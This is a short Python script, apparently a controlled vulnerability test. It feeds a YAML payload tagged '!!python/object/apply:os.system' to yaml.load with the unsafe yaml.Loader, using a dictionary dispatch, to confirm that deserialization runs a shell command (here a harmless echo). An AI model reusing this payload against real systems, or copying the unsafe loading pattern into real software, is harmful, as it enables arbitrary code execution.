import yaml


print("Starting controlled dictionary dispatch + PyYAML test...")

print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/apply:os.system ["echo RUNTIME_VULNERABLE_BEHAVIOR_CONFIRMED"]
"""


handlers = {
    "load": yaml.load
}

print("FUNCTION_STORED: handlers['load'] -> yaml.load")

operation = "load"
load_function = handlers[operation]

print("DYNAMIC_LOOKUP: handlers[operation]")

print("\nCalling dynamically dispatched yaml.load...")

result = load_function(payload, Loader=yaml.Loader)

print("\nRUNTIME_REACHED: dictionary dispatch -> yaml.load")
print("yaml.load returned:", result)
